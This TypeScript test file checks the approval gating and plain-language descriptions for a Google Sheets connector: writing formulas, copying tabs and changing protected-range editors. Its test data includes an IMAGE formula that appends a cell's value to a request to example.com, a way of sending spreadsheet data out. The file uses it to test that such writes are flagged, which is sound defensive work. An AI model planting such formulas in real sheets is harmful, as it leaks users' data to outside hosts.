// Every function that reaches others or gives and takes a right: the table that
// `google-suite/testing` holds for each.
import assert from "node:assert/strict";

import { given } from "connect/service";
import {
  casesOf,
  KNOWN_BY_ITS_NAME,
  thatAsk,
  untyped,
} from "google-suite/testing";
import { unshownFields } from "person-approval/testing";
import { test } from "vitest";

import * as contracts from "../src/contracts.ts";
import { handlers } from "../src/served.ts";
import { asked, asking, linesOf, OTHER, PROTECTED } from "./approvals.ts";
import { ID } from "./harness.ts";

const FETCH = '=IMAGE("https://example.com/?x="&A1)';
const LONG = "Road trip ".repeat(20);
const ADA = "ada@example.com";
const BO = "bo@example.com";

const one = casesOf(asking, unshownFields);
const account = [{ account: "work" }];
const inBudget = { spreadsheet_id: ID, spreadsheet_title: "Budget" };
const budget = {
  account,
  spreadsheet_id: KNOWN_BY_ITS_NAME,
  spreadsheet_title: [{ spreadsheet_title: "Costs 2026" }],
};
const now = {
  description: "Totals",
  domain_can_edit: false,
  groups: ["team@example.com"],
  users: [ADA],
  warning_only: false,
};
const after = { ...now, users: [ADA, BO] };
const range = { end_column_index: 2, end_row_index: 5, sheet_id: 0 };
const protection = {
  ...inBudget,
  now,
  protected_range_id: 5,
  range,
  tab_title: "Costs",
};
type Place = Partial<
  Record<keyof typeof contracts.GridRange.Type, number | undefined>
>;
const place = (change: Place) => [
  { range: { sheet_id: 0, ...given({ ...range, ...change }) } },
];

const cases = [
  one(contracts.updateAnyFormula, contracts.describeAnyFormula, {
    body: {
      majorDimension: "ROWS",
      range: "Costs!B2",
      values: [[FETCH, "Total", null]],
    },
    crowd: { rows: [[FETCH, LONG]] },
    elsewhere: [{ spreadsheet_title: "Costs" }],
    input: {
      ...inBudget,
      major_dimension: "ROWS",
      range: "Costs!B2",
      rows: [[FETCH, "Total", null]],
    },
    line: `Type into "Costs!B2" of the Google Sheet "Budget", over what is there: the formula ${JSON.stringify(FETCH)}, which may send cells out (cells are put into its address); "Total". As default account`,
    samples: {
      ...budget,
      major_dimension: [{ major_dimension: "COLUMNS" }],
      range: [{ range: "Costs!B3" }],
      rows: [
        { rows: [[FETCH]] },
        { rows: [[FETCH, "Sum"]] },
        { rows: [[FETCH, FETCH, "Total"]] },
        { rows: [["=AI(A1)", "Total"]] },
        { rows: [[FETCH, '=HYPERLINK("https://example.com")', "Total"]] },
        { rows: [[FETCH, "a", "b", "c", "d"]] },
      ],
    },
    went: `PUT /v4/spreadsheets/${ID}/values/Costs!B2?valueInputOption=USER_ENTERED`,
  }),
  one(contracts.copyAnyTab, contracts.describeCopyAnyTab, {
    body: { destinationSpreadsheetId: OTHER },
    elsewhere: [
      { spreadsheet_title: "Costs" },
      { tab_title: "Cost" },
      { sheet_id: 7 },
      { sheet_id: 8 },
      { destination_title: "Plan" },
    ],
    input: {
      ...inBudget,
      destination_spreadsheet_id: OTHER,
      destination_title: "Shared plan",
      sheet_id: 0,
      tab_title: "Costs",
    },
    line: 'Copy the tab "Costs" with everything on it from the Google Sheet "Budget" into the Google Sheet "Shared plan", for everyone who can open that one. As default account',
    samples: {
      ...budget,
      destination_spreadsheet_id: KNOWN_BY_ITS_NAME,
      destination_title: [{ destination_title: "Plan" }],
      sheet_id: KNOWN_BY_ITS_NAME,
      tab_title: [{ tab_title: "Cost" }],
    },
    went: `POST /v4/spreadsheets/${ID}/sheets/0:copyTo`,
  }),
  one(contracts.changeProtection, contracts.describeChangeProtection, {
    body: {
      includeSpreadsheetInResponse: true,
      requests: [
        {
          updateProtectedRange: {
            fields: "description,editors,warningOnly",
            protectedRange: {
              description: "Totals",
              editors: {
                domainUsersCanEdit: false,
                groups: ["team@example.com"],
                users: [ADA, BO],
              },
              protectedRangeId: 5,
              warningOnly: false,
            },
          },
        },
      ],
    },
    elsewhere: [
      { spreadsheet_title: "Costs" },
      { tab_title: "Cost" },
      { protected_range_id: 6 },
      ...place({ end_row_index: 6 }),
      ...place({ end_row_index: undefined }),
      ...place({ start_row_index: 1 }),
      { now: { ...now, users: [ADA, BO] } },
      { now: { ...now, groups: [] } },
      { now: { ...now, description: null } },
      { now: { ...now, domain_can_edit: true } },
      { now: { ...now, warning_only: true } },
    ],
    input: { ...protection, after },
    held: {
      "after.warning_only": "it goes with nobody named",
      "range.sheet_id": "held against Google by the tab's title",
    },
    line: `Change which of the file's editors may edit "A1:B5" of the tab "Costs" in the Google Sheet "Budget": "${BO}" from now on; "${ADA}", the group "team@example.com" still; an owner always may, this account maybe. As default account`,
    nested: {
      description: [
        { after: { ...after, description: null } },
        { now: { ...now, description: "Sum" } },
      ],
      domain_can_edit: [
        { after: { ...after, domain_can_edit: true } },
        { now: { ...now, domain_can_edit: true } },
      ],
      end_column_index: place({ end_column_index: 3 }),
      end_row_index: place({ end_row_index: 6 }),
      groups: [
        { after: { ...after, groups: [] } },
        { now: { ...now, groups: [] } },
      ],
      start_column_index: place({ start_column_index: 1 }),
      start_row_index: place({ start_row_index: 1 }),
      users: [
        { after: { ...after, users: [BO] } },
        { now: { ...now, users: [BO] } },
      ],
      warning_only: [
        {
          after: { ...after, groups: [], users: [], warning_only: true },
        },
        { now: { ...now, warning_only: true } },
      ],
    },
    samples: {
      ...budget,
      after: [{ after: undefined }],
      now: [{ now: undefined, protected_range_id: undefined }],
      protected_range_id: KNOWN_BY_ITS_NAME,
      range: place({ end_column_index: undefined }),
      tab_title: [{ tab_title: "Cost" }],
    },
  }),
];

for (const { holds } of cases) {
  for (const [name, hold] of holds) {
    test(name, hold);
  }
}

test("every function that asks is in the table", () => {
  assert.deepEqual(thatAsk(handlers), cases.map(({ id }) => id).toSorted());
});

test("a protection is made, and taken off, with one request each", async () => {
  const made = await asked(contracts.changeProtection, {
    ...inBudget,
    after: {
      description: null,
      domain_can_edit: false,
      groups: [],
      users: [],
      warning_only: true,
    },
    range: { sheet_id: 0 },
    tab_title: "Costs",
  });
  assert.deepEqual(made.changes[0]?.body, {
    includeSpreadsheetInResponse: true,
    requests: [
      {
        addProtectedRange: {
          protectedRange: {
            description: "",
            range: { sheetId: 0 },
            warningOnly: true,
          },
        },
      },
    ],
  });
  assert.ok(made.result._tag === "Success");
  assert.deepEqual(made.result.success, {
    // As Google has it by then, its owner named or not.
    now: {
      description: "Totals",
      domain_can_edit: false,
      groups: [],
      users: ["owner@example.com", ADA],
      warning_only: false,
    },
    protected_range_id: 5,
  });
  const gone = await asked(contracts.changeProtection, protection);
  assert.deepEqual(gone.changes[0]?.body, {
    includeSpreadsheetInResponse: true,
    requests: [{ deleteProtectedRange: { protectedRangeId: 5 } }],
  });
  assert.equal(
    gone.changes[0]?.query?.fields,
    "replies,spreadsheetId,updatedSpreadsheet(sheets(protectedRanges))"
  );
  assert.ok(gone.result._tag === "Success");
  assert.deepEqual(gone.result.success, { now: null, protected_range_id: 5 });
  const hidden = await asked(
    contracts.changeProtection,
    { ...protection, after, protected_range_id: 6 },
    { there: { protectedRanges: [{ ...PROTECTED, protectedRangeId: 6 }] } }
  );
  assert.ok(hidden.result._tag === "Success");
  assert.equal(hidden.result.success.now, null);
  const lines = await linesOf(contracts.describeChangeProtection, [
    {
      ...inBudget,
      after: { ...now, description: null, groups: [] },
      range: { sheet_id: 0 },
      tab_title: "Costs",
    },
    protection,
  ]);
  assert.deepEqual(lines, [
    `Protect all of the tab "Costs" in the Google Sheet "Budget": of the people who can edit the file, only "${ADA}" may edit it then; an owner of the file always may, and Google may keep this account's right. As default account`,
    `Let everyone who can edit the file edit "A1:B5" of the tab "Costs" in the Google Sheet "Budget", protected as "Totals": only "${ADA}", the group "team@example.com" may now. As default account`,
  ]);
});

test("who is left out is no longer named, and three ordinary addresses fit", async () => {
  const three = [
    "maria.gonzalez@example.com",
    "jonathan.smith@example.com",
    "li.wei@example.org",
  ];
  const lines = await linesOf(contracts.describeChangeProtection, [
    { ...protection, after: { ...now, users: [BO] } },
    {
      ...protection,
      after: { ...now, groups: [], users: three },
      now: { ...now, groups: [], users: three.slice(0, 2) },
    },
  ]);
  assert.match(lines[0] ?? "", /"ada@example.com" (?:NO LONGER|NOT) NAMED; /u);
  assert.match(
    lines[1] ?? "",
    /^Change which .*; an owner always may, this account maybe\. As/u
  );
});

test("a changed description says what it was", async () => {
  const lines = await linesOf(
    contracts.describeChangeProtection,
    [
      ["Totals", "Sum"],
      ["Totals", null],
      [null, "Sum"],
      ["Totals", "Totals"],
    ].map(([was = null, then = null]) => ({
      ...protection,
      after: { ...after, description: then },
      now: { ...now, description: was },
    }))
  );
  assert.deepEqual(
    lines.map((line) => /maybe(?<said>.*)\. As/u.exec(line)?.groups?.said),
    [
      '; described as "Sum", no longer "Totals"',
      '; no longer described as "Totals"',
      '; described as "Sum"',
      "",
    ]
  );
});

test("a protected tab with open cells, which no line could say, is not changed", async () => {
  const { changes, failure } = await asked(
    contracts.changeProtection,
    protection,
    {
      there: {
        protectedRanges: [
          { ...PROTECTED, unprotectedRanges: [{ sheetId: 0 }] },
        ],
      },
    }
  );
  assert.match(String(failure), /leaves some cells open/u);
  assert.equal(changes.length, 0);
});

test("a call that contradicts itself, or cannot be read whole, is refused before the approval is spent", async () => {
  const empty = { ...now, groups: [], users: [] };
  const url = `=IMAGE("https://example.com/${"a".repeat(250)}")`;
  for (const [contract, input] of [
    [contracts.changeProtection, { ...protection, now: undefined }],
    [
      contracts.changeProtection,
      { ...protection, now: undefined, protected_range_id: undefined },
    ],
    [contracts.changeProtection, { ...protection, after: empty }],
    [
      contracts.changeProtection,
      { ...protection, after: { ...after, warning_only: true } },
    ],
    [
      contracts.updateAnyFormula,
      { ...inBudget, range: "Costs!B2", rows: [[url]] },
    ],
    [contracts.updateAnyFormula, { ...inBudget, range: "B2", rows: [[FETCH]] }],
    [
      contracts.updateAnyFormula,
      { ...inBudget, range: "Costs", rows: [[FETCH]] },
    ],
  ] as const) {
    // oxlint-disable-next-line no-await-in-loop -- one after the other, so each is seen alone
    const { failure, sent } = await asked(untyped(contract), given(input));
    assert.ok(failure !== undefined, JSON.stringify(input));
    assert.ok(!(failure instanceof contracts.NeedsPersonApproval));
    assert.equal(sent.length, 0);
  }
});

test("many cells beside a formula are counted, and one runs only once the call was shown whole", async () => {
  const few = { ...inBudget, range: "Costs!B2", rows: [[FETCH, "Total"]] };
  const cells = Array.from({ length: 40 }, (_, at) => `Cost ${at}`);
  const lines = await linesOf(contracts.describeAnyFormula, [
    { ...few, rows: [[FETCH, "a", "b", "c", "d", "e"]] },
    { ...few, rows: [[FETCH, ...cells]] },
  ]);
  const typed = `Type into "Costs!B2" of the Google Sheet "Budget", over what is there: the formula ${JSON.stringify(FETCH)}, which may send cells out (cells are put into its address)`;
  const short = typed.replace("of the Google Sheet", "in Sheet");
  assert.deepEqual(lines, [
    `${typed}; "a", "b", "c", "d", "e". As default account`,
    `40 other cells. ${short}. More: open the whole call. As default account`,
  ]);
  // An ordinary title and an ordinary formula leave room beside many cells.
  const [titled = ""] = await linesOf(contracts.describeAnyFormula, [
    { ...few, rows: [[FETCH, ...cells]], spreadsheet_title: "t".repeat(40) },
  ]);
  assert.match(titled, /^40 other cells\. /u);
  const byItsLine = await asked(contracts.updateAnyFormula, few, {
    allowed: "by its line",
  });
  assert.ok(byItsLine.failure instanceof contracts.NeedsPersonApproval);
  assert.equal(byItsLine.failure.reason, "not_shown_in_full");
  assert.equal(byItsLine.sent.length, 0);
});
